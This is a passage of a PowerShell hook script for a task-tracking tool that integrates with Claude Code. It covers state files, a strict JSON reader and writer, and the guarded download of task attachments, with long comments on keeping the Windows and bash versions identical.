# window whose verdict was never computed, or widen one that was. Replay is the
# whole point; the fall-through to a live check exists only for the case where
# nothing was recorded at all.
function Invoke-ReplayNarrowingDecision {
    param([string]$Narrowed, [string]$TaskId)
    # -ceq, not -eq: PowerShell's -eq is case-INsensitive, and bash's `case
    # yes)` is exact. bash states the rule at stride-hook.sh:1846 - only the
    # exact literal narrows, and a truncated write, a hand-edited line or a
    # tampered file falls through to the WIDE path, which over-reports but can
    # never lose this task's own work. A case-insensitive compare takes the
    # other direction on exactly those inputs. Not the round-6 harness rule in
    # reverse: that one widened a gate over Windows environment variable NAMES,
    # which really are case-insensitive; this compares a VALUE read out of a
    # file, where no platform argument applies.
    if ($Narrowed -ceq 'yes') { return $true }
    if ($Narrowed -eq '') { return [bool](Test-AnotherOpenWindowExists -SelfTaskId $TaskId) }
    return $false
}

function Get-CarriedWindowRecordLine {
    param([string[]]$BaseRecordLine, [string]$ExcludeTaskId)
    $out = New-Object System.Collections.Generic.List[string]
    foreach ($line in @($BaseRecordLine)) {
        if ($line -notmatch '^TASK_BASE_REF_([A-Za-z0-9_]+)=') { continue }
        $id = $Matches[1]
        if ($id -match '^(TRUSTED|OWNER|UNPROVEN)\z') { continue }
        # A claim clears its OWN stale verdict, as bash does; the partners of
        # every other surviving window are carried.
        if ($ExcludeTaskId -and $id -eq $ExcludeTaskId) { continue }
        foreach ($k in @(
            (Get-TaskHeadRefKey  -TaskId $id),
            (Get-TaskOwnedKey    -TaskId $id),
            (Get-TaskBaseAtKey   -TaskId $id),
            (Get-TaskNarrowedKey -TaskId $id)
        )) {
            # '' is Get-TaskRecordKey's digits-only refusal - the D269 guard.
            # Skipping here routes through that guard rather than around it.
            if (-not $k) { continue }
            $r = Read-TaskRecord -Key $k
            if (-not $r.Found) { continue }
            $out.Add($k + '=' + (ConvertTo-ShSingleQuoted -Value $r.Value)) | Out-Null
        }
    }
    return $out.ToArray()
}


# (D118) Canonical API-response snapshot. When present, after_goal detection,
# env forwarding, and the claim env-cache refresh prefer it over the harness-
# truncatable tool_response.stdout. Best-effort fast path only — the reliability
# guarantee is D119's hook-initiated fresh call.
$ResponseFile = Join-Path (Get-StrideDir) '.last-api-response.json'

# (W2123) Loop state — the mirror of the bash twin's $LOOP_STATE_FILE. The Stop
# gate cannot refuse an action it has no evidence for, so a successful
# completion records that it happened and the next claim clears it. Written by
# the hook rather than the agent on purpose: an agent-written marker is exactly
# as skippable as the instruction it replaces.
$LoopStateFile = Join-Path (Get-StrideDir) '.loop-state.json'

# (D234) Durable per-hook result — the mirror of the bash twin's
# write_hook_result. Invoke-StrideSection writes its structured JSON straight to
# the host stdout stream, but Claude Code's PreToolUse contract sends exit-0
# stdout to the transcript, NOT to the model, so on the success path there is
# nothing the agent can read a duration back from. This file is that channel.
#
# ONE FILE PER HOOK, not one keyed file: after_doing and before_review must not
# overwrite each other, and separate paths make that structural rather than
# something a writer has to remember.
#
# A MISSING FILE IS NORMAL AND MEANS "KEEP 0". In plugin mode every .stride.md
# section body is empty, the section returns before doing any work and emits
# nothing, and 0 is the truthful answer. Readers must never treat absence as an
# error, a retry, or a licence to invent a figure.
# (D238) Sections buffered for stdout. Claude Code parses a hook's stdout as ONE
# JSON document, and Invoke-StrideSection emits one object per section — so when
# a primary section AND `## after_goal` both ran, stdout carried two concatenated
# documents, a strict parse failed with "Extra data", and every harness-facing
# field in the stream was dropped. That is what made D228's
# hookSpecificOutput.additionalContext channel inert in the common configuration.
#
# Never verify this with jq: `jq .` and `jq -s` both accept a concatenated
# stream, which is exactly how a D228 guard test asserted the broken value and
# passed. Verify with a strict parser (python json.loads).
$script:PendingSections = @()

# One section -> that section's object, byte-identical to what shipped before.
# More than one -> a wrapper carrying them in order, with hookSpecificOutput
# hoisted to the root because the harness only reads the document root. The
# wrapper has no "hook" key and section objects always do, so
# `if .hook then <single> else .sections[] end` discriminates without guessing.
# Matches the bash twin's shape exactly (whitespace aside — this side emits
# compact JSON, that side pretty-prints, which predates D238).
function Emit-HookStdout {
    if ($script:PendingSections.Count -eq 0) { return }
    if ($script:PendingSections.Count -eq 1) {
        [Console]::Out.WriteLine($script:PendingSections[0])
        return
    }
    try {
        $objs = @($script:PendingSections | ForEach-Object { $_ | ConvertFrom-Json })
        $wrapper = [ordered]@{ sections = $objs }
        foreach ($o in $objs) {
            if ($o.PSObject.Properties.Name -contains 'hookSpecificOutput' -and $o.hookSpecificOutput) {
                $wrapper['hookSpecificOutput'] = $o.hookSpecificOutput
            }
        }
        [Console]::Out.WriteLine(($wrapper | ConvertTo-Json -Depth 8 -Compress))
    } catch {
        # Never lose the primary result to a merge failure: emitting it alone is
        # strictly better than emitting a stream nothing can parse. The durable
        # per-hook result files (D234) still carry every section's detail.
        [Console]::Out.WriteLine($script:PendingSections[0])
    }
}

function Get-HookResultFile {
    param([string]$Hook)
    return (Join-Path (Get-StrideDir) (".hook-result-{0}.json" -f $Hook))
}

# Best-effort and never fatal: a hook must not fail because a duration could not
# be recorded. Written to a temp name then moved, so a reader never sees a
# half-file. Both paths are in .stride/, so the move is same-volume.
function Write-HookResult {
    param([string]$Hook, [string]$Json)
    # MUST be initialised before the try: Set-StrictMode -Version Latest (:14)
    # makes reading an unset variable throw, so a failure in New-Item — before
    # $_tmp is assigned — would throw AGAIN inside the catch and propagate out
    # of the function, breaking the never-fatal guarantee on exactly the path
    # the catch exists to absorb. Verified: without this the function throws
    # "The variable '$_tmp' cannot be retrieved because it has not been set."
    $_tmp = $null
    try {
        $_dir = Get-StrideDir
        if (-not (Test-Path -LiteralPath $_dir)) {
            New-Item -ItemType Directory -Force -Path $_dir -ErrorAction Stop | Out-Null
        }
        $_dest = Get-HookResultFile -Hook $Hook
        $_tmp = Join-Path $_dir ("hook-result.{0}.tmp" -f ([System.IO.Path]::GetRandomFileName()))
        [System.IO.File]::WriteAllText($_tmp, $Json + "`n")
        Move-StrideStateFile -Tmp $_tmp -Dest $_dest
    } catch {
        # Deliberately swallowed — see "never fatal" above.
        if ($_tmp -and (Test-Path -LiteralPath $_tmp)) {
            Remove-Item -LiteralPath $_tmp -Force -ErrorAction SilentlyContinue
        }
    }
}

# (W2123) Loop-state helpers — the PowerShell half of the bash twins
# loop_state_safe / loop_state_payload_ok / write_loop_state /
# record_loop_state_for_completion in stride-hook.sh.
#
# ONE DOCUMENTED DIVERGENCE, on the same axis and for the same reason as the
# env-cache write above (:74-86): stride-hook.sh execs powershell.exe (Windows
# PowerShell 5.1), whose .NET Framework has no File.Move(src, dst, overwrite),
# so `-Force` there is delete-then-move. "Never partial" holds on both hosts —
# a reader sees the complete old file or none — but "never absent" holds only
# on pwsh 7+ and the bash half. That degrades safely here: the gate this file
# feeds reads an absent file as "no completion awaiting a claim", so the window
# costs a missed gate, never a false one.

# Structurally keep response bodies, task free text and credentials out of the
# file: every string that reaches it must first match a conservative charset.
# -cmatch, not -match, so the charset is case-sensitive as written.
#
# \z, NOT $. In .NET, `$` matches at end-of-string OR immediately before a
# trailing newline, so `abc\n` would pass here and be recorded verbatim while
# the bash twin's `case ... *[!A-Za-z0-9_.:-]*` refuses it and degrades it to
# "unknown" — a cross-half divergence in exactly the charset gate whose job is
# to be identical. `\z` matches only at the very end, so the halves agree.
function Test-LoopStateSafe {
    param([string]$Value)
    if (-not $Value) { return $false }
    if ($Value.Length -gt 64) { return $false }
    return ($Value -cmatch '\A[A-Za-z0-9_.:-]+\z')
}

# Strip trailing newlines BEFORE validating, because that is what the bash twin
# unavoidably does: it reads both values through `$( ... )`, and command
# substitution strips every trailing newline. Without this the halves diverge on
# exactly one input — a value ending in "`n" — with bash recording the stripped
# form and PowerShell refusing it as unsafe.
#
# LF ONLY, deliberately: `$( )` strips linefeeds and leaves a carriage return
# behind, which bash's charset glob then refuses. Stripping CRLF here would
# record "abc" for "abc`r`n" where bash records "unknown" — closing the LF
# divergence by opening a CR one. Interior newlines are NOT stripped and both
# halves still refuse them, which is the behaviour that matters: the charset
# gate keeps a response body or a token out either way.
function ConvertTo-LoopStateValue {
    param([string]$Value)
    if ($null -eq $Value) { return '' }
    return ($Value -creplace '\n+\z', '')
}

# A payload describes a SUCCESSFUL completion only when it carries the two
# fields the state file is built from. Every non-success body the API emits
# lacks `.data` entirely, so this is the discriminator between a 2xx and a 422.
# Every property read is guarded: Set-StrictMode -Version Latest (:14) makes
# reading an absent property a terminating error.
function Test-LoopStatePayloadOk {
    param($Payload)
    if ($null -eq $Payload) { return $false }
    if ($Payload -isnot [PSCustomObject]) { return $false }
    if ($Payload.PSObject.Properties.Name -notcontains 'data') { return $false }
    $d = $Payload.data
    if ($null -eq $d -or $d -isnot [PSCustomObject]) { return $false }
    if ($d.PSObject.Properties.Name -notcontains 'identifier') { return $false }
    if ($d.PSObject.Properties.Name -notcontains 'needs_review') { return $false }
    if ($d.identifier -isnot [string] -or -not $d.identifier) { return $false }
    if ($d.needs_review -isnot [bool]) { return $false }
    return $true
}

# (W2248) The claimed task's own record, .stride/.task-<IDENTIFIER>.json — the
# twin of the bash write_task_file; read its comment for why the file exists and
# why only a claim that proved its own identity (D226) writes it.
#
# The content is the RAW text of the response's top-level `data` member, with
# whitespace outside strings removed — never a ConvertTo-Json re-serialisation.
# Re-serialising is not faithful here: PowerShell 7 coerces ISO timestamps to
# DateTime and rewrites their offsets, drops some control escapes, and 5.1
# escapes <>&. For the compact JSON the API emits this text matches the bash
# twin's `jq -c '.data'` byte for byte, with one known exception: jq lower-cases
# \u escapes, so a control character the API writes as \u001F differs in case.
# The two files are always equal as JSON; consumers must compare them as JSON.
function Get-TopLevelMemberJson {
    param([string]$Text, [string]$Name)
    if (-not $Text) { return $null }
    $sb = New-Object System.Text.StringBuilder
    $depth = 0; $inStr = $false; $esc = $false
    $wantKey = $false; $strIsKey = $false; $strStart = -1; $pendingKey = $null
    $capturing = $false; $capDepth = 0
    for ($i = 0; $i -lt $Text.Length; $i++) {
        $c = $Text[$i]
        if ($capturing) {
            if ($inStr) {
                [void]$sb.Append($c)
                if ($esc) { $esc = $false }
                elseif ($c -eq [char]'\') { $esc = $true }
                elseif ($c -eq [char]'"') { $inStr = $false }
                continue
            }
            if ([char]::IsWhiteSpace($c)) { continue }
            if ($capDepth -eq 0 -and $c -ne [char]'{') { return $null }
            [void]$sb.Append($c)
            if ($c -eq [char]'"') { $inStr = $true }
            elseif ($c -eq [char]'{' -or $c -eq [char]'[') { $capDepth++ }
            elseif ($c -eq [char]'}' -or $c -eq [char]']') {
                $capDepth--
                if ($capDepth -eq 0) { return $sb.ToString() }
            }
            continue
        }
        if ($inStr) {
            if ($esc) { $esc = $false }
            elseif ($c -eq [char]'\') { $esc = $true }
            elseif ($c -eq [char]'"') {
                $inStr = $false
                if ($strIsKey) { $pendingKey = $Text.Substring($strStart, $i - $strStart); $wantKey = $false }
            }
            continue
        }
        if ($c -eq [char]'"') {
            $inStr = $true; $strIsKey = ($depth -eq 1 -and $wantKey); $strStart = $i + 1
        } elseif ($c -eq [char]'{' -or $c -eq [char]'[') {
            $depth++
            if ($depth -eq 1) { $wantKey = ($c -eq [char]'{') }
        } elseif ($c -eq [char]'}' -or $c -eq [char]']') {
            $depth--
        } elseif ($c -eq [char]',' -and $depth -eq 1) {
            $wantKey = $true
        } elseif ($c -eq [char]':' -and $depth -eq 1) {
            if ($pendingKey -ceq $Name) { $capturing = $true }
            $pendingKey = $null
        }
    }
    return $null
}

function Get-TaskFileStem {
    param($Task)
    if ($null -eq $Task) { return '' }
    $props = $Task.PSObject.Properties.Name
    if (($props -contains 'identifier') -and ($Task.identifier -is [string]) -and
        ($Task.identifier -cmatch '\A[A-Za-z0-9_-]{1,64}\z')) {
        return $Task.identifier
    }
    if ($props -contains 'id') {
        $id = $Task.id
        if (($id -is [int] -or $id -is [long]) -and $id -ge 0) { return [string]$id }
        if (($id -is [string]) -and ($id -cmatch '\A[0-9]{1,20}\z')) { return $id }
    }
    return ''
}

function Write-TaskFile {
    param($Task, [string]$Text)
    $stem = Get-TaskFileStem $Task
    if (-not $stem) {
        [Console]::Error.WriteLine('stride-hook: the claimed task has no safe identifier or id; not writing the task file')
        return
    }
    if (-not $Text) {
        [Console]::Error.WriteLine('stride-hook: could not isolate the claimed task text; not writing the task file')
        return
    }
    $dest = Join-Path (Get-StrideDir) (".task-{0}.json" -f $stem)
    if ((Test-Path -LiteralPath $dest) -and -not (Test-Path -LiteralPath $dest -PathType Leaf)) {
        [Console]::Error.WriteLine('stride-hook: task-file path is not a regular file; not recording')
        return
    }
    $_tmp = $null
    try {
        $_dir = Get-StrideDir
        if (-not (Test-Path -LiteralPath $_dir)) {
            New-Item -ItemType Directory -Force -Path $_dir -ErrorAction Stop | Out-Null
        }
        $_tmp = Join-Path $_dir ("task-file.{0}.tmp" -f ([System.IO.Path]::GetRandomFileName()))
        # Two-argument WriteAllText is UTF-8 WITHOUT a byte-order mark on 5.1 and 7.
        [System.IO.File]::WriteAllText($_tmp, $Text + "`n")
        Move-StrideStateFile -Tmp $_tmp -Dest $dest
    } catch {
        [Console]::Error.WriteLine('stride-hook: could not write the task file; continuing')
        if ($_tmp -and (Test-Path -LiteralPath $_tmp)) {
            Remove-Item -LiteralPath $_tmp -Force -ErrorAction SilentlyContinue
        }
    }
}

# ============================================================================
# (W2522) Task attachments -- the twin of stride-hook.sh's
# download_task_attachments. The contract is docs/porting-attachments.md; every
# name, cap, reason code and manifest field below comes from it, and the two
# halves write byte-identical manifest.json files for the same claim.
#
# Field values come from the RAW claim text through ConvertFrom-StrideJsonText,
# never ConvertFrom-Json: pwsh 7 turns an ISO 8601 string such as uploaded_at
# into a DateTime, and neither host round-trips a number literal, so a
# re-serialised value would not match what jq writes. Numbers keep their
# literal text; objects keep their key order (a duplicate key keeps its first
# position and its last value, as jq does).
#
# Windows PowerShell 5.1 is the shipping host: no ternary, no ??, no
# -SkipHttpErrorCheck. Requests go through System.Net.HttpWebRequest, which
# behaves the same on 5.1 and 7 for what this needs: AllowAutoRedirect off (a
# 3xx is recorded as http_<code>, so the token never follows a redirect), an
# explicit curl-like UserAgent, and a counted body copy that stops past
# byte_size.
# ============================================================================
$script:AttachmentFileBytes = 26214400
$script:AttachmentMaxFiles = 20
$script:AttachmentTotalBytes = 104857600
$script:AttachmentBudgetSeconds = 120

# Minimal JSON reader. Returns OrderedDictionary for objects, object[] for
# arrays, [string], $true/$false/$null, and a number as a PSCustomObject whose
# one property, StrideJsonNumber, holds the literal text. Throws on malformed
# input; the caller treats a throw as "no attachment list".
$script:StrideJsonNumberRe = New-Object System.Text.RegularExpressions.Regex('\G-?(0|[1-9][0-9]*)(\.[0-9]+)?([eE][+-]?[0-9]+)?')
$script:StrideJsonStopChars = [char[]]@([char]'"', [char]'\')

function ConvertFrom-StrideJsonText {
    param([string]$Text)
    $state = @{ s = $Text; i = 0 }
    $value = Read-StrideJsonValue $state
    Skip-StrideJsonSpace $state
    if ($state.i -ne $state.s.Length) { throw 'trailing data' }
    return , $value
}

function Skip-StrideJsonSpace {
    param($State)
    while ($State.i -lt $State.s.Length) {
        $c = $State.s[$State.i]
        if ($c -eq [char]' ' -or $c -eq [char]"`t" -or $c -eq [char]"`n" -or $c -eq [char]"`r") { $State.i++ } else { break }
    }
}

function Read-StrideJsonValue {
    param($State)
    Skip-StrideJsonSpace $State
    if ($State.i -ge $State.s.Length) { throw 'unexpected end' }
    $c = $State.s[$State.i]
    if ($c -eq [char]'{') {
        $State.i++
        $obj = New-Object System.Collections.Specialized.OrderedDictionary
        Skip-StrideJsonSpace $State
        if ($State.i -lt $State.s.Length -and $State.s[$State.i] -eq [char]'}') { $State.i++; return , $obj }
        while ($true) {
            Skip-StrideJsonSpace $State
            if ($State.i -ge $State.s.Length -or $State.s[$State.i] -ne [char]'"') { throw 'expected key' }
            $key = Read-StrideJsonString $State
            Skip-StrideJsonSpace $State
            if ($State.i -ge $State.s.Length -or $State.s[$State.i] -ne [char]':') { throw 'expected colon' }
            $State.i++
            $val = Read-StrideJsonValue $State
            $obj[$key] = $val
            Skip-StrideJsonSpace $State
            if ($State.i -ge $State.s.Length) { throw 'unexpected end' }
            if ($State.s[$State.i] -eq [char]',') { $State.i++; continue }
            if ($State.s[$State.i] -eq [char]'}') { $State.i++; return , $obj }
            throw 'expected , or }'
        }
    }
    if ($c -eq [char]'[') {
        $State.i++
        $list = New-Object System.Collections.ArrayList
        Skip-StrideJsonSpace $State
        if ($State.i -lt $State.s.Length -and $State.s[$State.i] -eq [char]']') { $State.i++; return , ($list.ToArray()) }
        while ($true) {
            $val = Read-StrideJsonValue $State
            [void]$list.Add($val)
            Skip-StrideJsonSpace $State
            if ($State.i -ge $State.s.Length) { throw 'unexpected end' }
            if ($State.s[$State.i] -eq [char]',') { $State.i++; continue }
            if ($State.s[$State.i] -eq [char]']') { $State.i++; return , ($list.ToArray()) }
            throw 'expected , or ]'
        }
    }
    if ($c -eq [char]'"') { return (Read-StrideJsonString $State) }
    # Compare in place rather than taking a Substring of the rest of the text,
    # which would make every scalar cost the length of the document.
    if ([string]::CompareOrdinal($State.s, $State.i, 'true', 0, 4) -eq 0) { $State.i += 4; return $true }
    if ([string]::CompareOrdinal($State.s, $State.i, 'false', 0, 5) -eq 0) { $State.i += 5; return $false }
    if ([string]::CompareOrdinal($State.s, $State.i, 'null', 0, 4) -eq 0) { $State.i += 4; return $null }
    $m = $script:StrideJsonNumberRe.Match($State.s, $State.i)
    if (-not $m.Success -or $m.Length -eq 0) { throw 'unexpected character' }
    $State.i += $m.Length
    return [pscustomobject]@{ StrideJsonNumber = $m.Value }
}

function Read-StrideJsonString {
    param($State)
    $State.i++
    $sb = New-Object System.Text.StringBuilder
    while ($true) {
        if ($State.i -ge $State.s.Length) { throw 'unterminated string' }
        # Copy the run up to the next quote or backslash in one call.
        $stop = $State.s.IndexOfAny($script:StrideJsonStopChars, $State.i)
        if ($stop -lt 0) { throw 'unterminated string' }
        if ($stop -gt $State.i) {
            [void]$sb.Append($State.s, $State.i, $stop - $State.i)
            $State.i = $stop
        }
        $c = $State.s[$State.i]
        if ($c -eq [char]'"') { $State.i++; return $sb.ToString() }
        if ($c -eq [char]'\') {
            if ($State.i + 1 -ge $State.s.Length) { throw 'bad escape' }
            $e = $State.s[$State.i + 1]
            $State.i += 2
            switch -CaseSensitive ([string]$e) {
                '"' { [void]$sb.Append('"') }
                '\' { [void]$sb.Append('\') }
                '/' { [void]$sb.Append('/') }
                'b' { [void]$sb.Append([char]8) }
                'f' { [void]$sb.Append([char]12) }
                'n' { [void]$sb.Append([char]10) }
                'r' { [void]$sb.Append([char]13) }
                't' { [void]$sb.Append([char]9) }
                'u' {
                    if ($State.i + 4 -gt $State.s.Length) { throw 'bad unicode escape' }
                    $hex = $State.s.Substring($State.i, 4)
                    if ($hex -notmatch '\A[0-9A-Fa-f]{4}\z') { throw 'bad unicode escape' }
                    [void]$sb.Append([char][Convert]::ToInt32($hex, 16))
                    $State.i += 4
                }
                default { throw 'bad escape' }
            }
            continue
        }
    }
}

function Test-StrideJsonNumber {
    param($Value)
    return ($null -ne $Value -and $Value -is [System.Management.Automation.PSCustomObject] -and
        ($Value.PSObject.Properties.Name -contains 'StrideJsonNumber'))
}

# A JSON number's value as [decimal] when it is integral, else $null. jq's
# `. == floor` test, applied to the literal.
function Get-StrideJsonInteger {
    param($Value)
    if (-not (Test-StrideJsonNumber $Value)) { return $null }
    $d = [decimal]0
    $styles = [System.Globalization.NumberStyles]::Float
    if (-not [decimal]::TryParse($Value.StrideJsonNumber, $styles, [System.Globalization.CultureInfo]::InvariantCulture, [ref]$d)) { return $null }
    if ($d -ne [decimal]::Floor($d)) { return $null }
    return $d
}

# jq -c's string escaping, exactly: \" \\ \b \f \n \r \t, every other control
# character and DEL as \u00xx in lowercase hex, everything else literal.
# ConvertTo-Json cannot be used: 5.1 escapes < > & ' and 7 does not.
function ConvertTo-StrideJsonString {
    param([string]$Text)
    $sb = New-Object System.Text.StringBuilder
    [void]$sb.Append('"')
    foreach ($ch in $Text.ToCharArray()) {
        $code = [int]$ch
        if ($code -eq 34) { [void]$sb.Append('\"') }
        elseif ($code -eq 92) { [void]$sb.Append('\\') }
        elseif ($code -eq 8) { [void]$sb.Append('\b') }
        elseif ($code -eq 12) { [void]$sb.Append('\f') }
        elseif ($code -eq 10) { [void]$sb.Append('\n') }
        elseif ($code -eq 13) { [void]$sb.Append('\r') }
        elseif ($code -eq 9) { [void]$sb.Append('\t') }
        elseif ($code -lt 32 -or $code -eq 127) { [void]$sb.Append(('\u{0:x4}' -f $code)) }
        else { [void]$sb.Append($ch) }
    }
    [void]$sb.Append('"')
    return $sb.ToString()
}

function ConvertTo-StrideJson {
    param($Value)
    if ($null -eq $Value) { return 'null' }
    if ($Value -is [bool]) { if ($Value) { return 'true' } else { return 'false' } }
    if ($Value -is [string]) { return (ConvertTo-StrideJsonString $Value) }
    if (Test-StrideJsonNumber $Value) { return $Value.StrideJsonNumber }
    if ($Value -is [int] -or $Value -is [long] -or $Value -is [decimal]) {
        return $Value.ToString([System.Globalization.CultureInfo]::InvariantCulture)
    }
    if ($Value -is [System.Collections.IDictionary]) {
        $parts = New-Object System.Collections.ArrayList
        foreach ($k in $Value.Keys) {
            [void]$parts.Add((ConvertTo-StrideJsonString ([string]$k)) + ':' + (ConvertTo-StrideJson $Value[$k]))
        }
        return '{' + ($parts -join ',') + '}'
    }
    if ($Value -is [System.Array]) {
        $parts = New-Object System.Collections.ArrayList
        foreach ($v in $Value) { [void]$parts.Add((ConvertTo-StrideJson $v)) }
        return '[' + ($parts -join ',') + ']'
    }
    return (ConvertTo-StrideJsonString ([string]$Value))
}

# The saved name, one '_' per Unicode code point outside A-Za-z0-9._- (a
# surrogate pair is one code point, as jq's explode sees it).
function Get-AttachmentSafeName {
    param($Filename)
    $name = ''
    if ($Filename -is [string]) { $name = $Filename }
    $cut = [Math]::Max($name.LastIndexOf('/'), $name.LastIndexOf('\'))
    if ($cut -ge 0) { $name = $name.Substring($cut + 1) }
    $sb = New-Object System.Text.StringBuilder
    $i = 0
    while ($i -lt $name.Length) {
        $ch = $name[$i]
        if ([char]::IsHighSurrogate($ch) -and ($i + 1) -lt $name.Length -and [char]::IsLowSurrogate($name[$i + 1])) {
            [void]$sb.Append('_'); $i += 2; continue
        }
        if (($ch -ge [char]'0' -and $ch -le [char]'9') -or ($ch -ge [char]'A' -and $ch -le [char]'Z') -or
            ($ch -ge [char]'a' -and $ch -le [char]'z') -or $ch -eq [char]'-' -or $ch -eq [char]'.' -or $ch -eq [char]'_') {
            [void]$sb.Append($ch)
        } else {
            [void]$sb.Append('_')
        }
        $i++
    }
    $name = $sb.ToString().TrimStart([char]'.')
    if ($name.Length -gt 100) {
        $d = $name.LastIndexOf('.')
        if ($d -gt 0 -and ($name.Length - $d) -le 16) {
            $ext = $name.Substring($d)
            $name = $name.Substring(0, 100 - $ext.Length) + $ext
        } else {
            $name = $name.Substring(0, 100)
        }
    }
    if ($name.Length -eq 0) { $name = 'attachment' }
    return $name
}

# The id as jq's tostring renders it, when it passes the id rule; else ''.
function Get-AttachmentIdString {
    param($Id)
    $s = $null
    if ($Id -is [string]) { $s = $Id }
    elseif (Test-StrideJsonNumber $Id) {
        # A number id must be written as plain digits: jq 1.7 renders 1e3 as
        # "1E+3" where this half keeps the literal, so both halves refuse it.
        if ($Id.StrideJsonNumber -cmatch '\A[0-9]{1,64}\z') { $s = $Id.StrideJsonNumber }
    }
    if ($null -ne $s -and $s -cmatch '\A[A-Za-z0-9-]{1,64}\z') { return $s }
    return ''
}

function Get-AttachmentBudgetSeconds {
    $b = [string]$env:STRIDE_ATTACHMENT_BUDGET_SECONDS
    if ($b -cmatch '\A[0-9]{1,3}\z') {
        $n = [int]$b
        if ($n -le $script:AttachmentBudgetSeconds) { return $n }
    }
    return $script:AttachmentBudgetSeconds
}

function Test-AttachmentDirOk {
    param([string]$Path)
    if (-not (Test-Path -LiteralPath $Path)) { return $true }
    $item = Get-Item -LiteralPath $Path -Force -ErrorAction SilentlyContinue
    if ($null -eq $item) { return $false }
    if ($item.Attributes -band [System.IO.FileAttributes]::ReparsePoint) { return $false }
    return [bool]($item.PSIsContainer)
}

# Remove a task's attachment directory, manifest.json first. Called only after
# Test-AttachmentDirOk passed, so $Path is a real directory and not a link;
# [IO.Directory]::Delete does not follow links inside it on either edition.
function Remove-AttachmentTaskDir {
    param([string]$Path)
    if (-not (Test-Path -LiteralPath $Path -PathType Container)) { return }
    try { [System.IO.File]::Delete((Join-Path $Path 'manifest.json')) } catch { }
    try { [System.IO.Directory]::Delete($Path, $true) } catch { }
}

# Write text as UTF-8 without a BOM, staged in $Dir and renamed onto $Dest.
function Write-AttachmentFileAtomic {
    param([string]$Dir, [string]$Dest, [string]$Text)
    $tmp = Join-Path $Dir ('.stage.{0}' -f ([System.IO.Path]::GetRandomFileName()))
    try {
        [System.IO.File]::WriteAllText($tmp, $Text, (New-Object System.Text.UTF8Encoding($false)))
        Move-Item -LiteralPath $tmp -Destination $Dest -Force -ErrorAction Stop
        return $true
    } catch {
        if (Test-Path -LiteralPath $tmp) { Remove-Item -LiteralPath $tmp -Force -ErrorAction SilentlyContinue }
        return $false
    }
}

# One GET. Returns the manifest reason, or $null when the body was saved to
# $PartPath with exactly $Size bytes. The token travels only in this request's
# header; a 3xx is not followed.
function Invoke-AttachmentRequest {
    param([string]$Url, [string]$Token, [string]$PartPath, [decimal]$Size, [int]$TimeoutMs, [DateTime]$Deadline)
    $resp = $null
    $stream = $null
    $out = $null
    try {
        # Windows PowerShell 5.1 on an older .NET may not offer TLS 1.2 by
        # default, and the hosted API requires it. Adding it is harmless on 7.
        try {
            [System.Net.ServicePointManager]::SecurityProtocol = [System.Net.ServicePointManager]::SecurityProtocol -bor [System.Net.SecurityProtocolType]::Tls12
        } catch { }
        $req = [System.Net.HttpWebRequest]::Create($Url)
        $req.Method = 'GET'
        $req.AllowAutoRedirect = $false
        $req.UserAgent = 'curl/8.0 (stride-hook.ps1)'
        $req.Timeout = $TimeoutMs
        $req.ReadWriteTimeout = $TimeoutMs
        if ($Token) { $req.Headers.Add('Authorization', "Bearer $Token") }
        try {
            $resp = $req.GetResponse()
        } catch [System.Net.WebException] {
            if ($_.Exception.Response) {
                $code = [int]$_.Exception.Response.StatusCode
                $_.Exception.Response.Close()
                return ('http_{0}' -f $code)
            }
            if ($_.Exception.Status -eq [System.Net.WebExceptionStatus]::Timeout -or
                [DateTime]::UtcNow -ge $Deadline) { return 'time_budget' }
            return 'transport'
        }
        $code = [int]$resp.StatusCode
        if ($code -ne 200) { return ('http_{0}' -f $code) }
        if ($resp.ContentLength -gt 0 -and [decimal]$resp.ContentLength -gt $Size) { return 'size_mismatch' }
        $stream = $resp.GetResponseStream()
        $out = [System.IO.File]::Open($PartPath, [System.IO.FileMode]::Create, [System.IO.FileAccess]::Write)
        $buf = New-Object byte[] 65536
        $total = [decimal]0
        while ($true) {
            # Each read is held to what is left of the budget, so a server that
            # drips bytes cannot stretch one request past the deadline.
            $waitMs = [int][Math]::Floor(($Deadline - [DateTime]::UtcNow).TotalMilliseconds)
            if ($waitMs -le 0) { $req.Abort(); return 'time_budget' }
            $pending = $stream.ReadAsync($buf, 0, $buf.Length)
            if (-not $pending.Wait($waitMs)) { $req.Abort(); return 'time_budget' }
            $n = $pending.Result
            if ($n -le 0) { break }
            $total += $n
            if ($total -gt $Size) { return 'size_mismatch' }
            $out.Write($buf, 0, $n)
            if ([DateTime]::UtcNow -ge $Deadline) { return 'time_budget' }
        }
        if ($total -ne $Size) { return 'size_mismatch' }
        return $null
    } catch {
        # A read that ran past the budget surfaces as an IOException or a
        # WebException depending on the host; the clock decides, not the type.
        if ([DateTime]::UtcNow -ge $Deadline) { return 'time_budget' }
        return 'transport'
    } finally {
        if ($out) { $out.Dispose() }
        if ($stream) { $stream.Dispose() }
        if ($resp) { $resp.Close() }
    }
}

# (D403) The key two saved names collide on: letter case folded (APFS and
# NTFS fold it) and trailing dots dropped (Windows strips them), so id "a"
# with "b-x.txt." and id "a-b" with "x.txt" are one file. The bash twin is
# the names[] key in ATTACHMENT_PLAN_JQ.
function Get-AttachmentNameKey {
    param([string]$Name)
    return $Name.ToLowerInvariant().TrimEnd('.')
}

# Download every attachment the proven claim lists. $TaskText is the RAW text
# of the claim's `data` object (never the canonical response file). Never
# throws, never writes to stdout.
function Invoke-TaskAttachmentDownload {
    param([string]$TaskText)
    try {
        $task = ConvertFrom-StrideJsonText $TaskText
    } catch {
        return
    }
    if (-not ($task -is [System.Collections.IDictionary])) { return }
    $stemObj = [pscustomobject]@{ identifier = $task['identifier']; id = $null }
    $tid = $null
    if ((Test-StrideJsonNumber $task['id']) -and ($task['id'].StrideJsonNumber -cmatch '\A[0-9]{1,20}\z')) { $tid = $task['id'].StrideJsonNumber }
    elseif (($task['id'] -is [string]) -and ($task['id'] -cmatch '\A[0-9]{1,20}\z')) { $tid = $task['id'] }
    # Get-TaskFileStem takes ints; the stem is the identifier, else the id text.
    $stem = ''
    if (($task['identifier'] -is [string]) -and ($task['identifier'] -cmatch '\A[A-Za-z0-9_-]{1,64}\z')) { $stem = $task['identifier'] }
    elseif ($null -ne $tid) { $stem = [string]$tid }
    if (-not $stem) { return }
    $root = Join-Path $ProjectDir '.stride'
    $adir = Join-Path $root 'attachments'
    $tdir = Join-Path $adir $stem
    $list = @()
    if ($task.Contains('attachments') -and ($task['attachments'] -is [System.Array])) { $list = $task['attachments'] }
    if (-not (Test-AttachmentDirOk $root) -or -not (Test-AttachmentDirOk $adir) -or -not (Test-AttachmentDirOk $tdir)) {
        if ($list.Count -gt 0) {
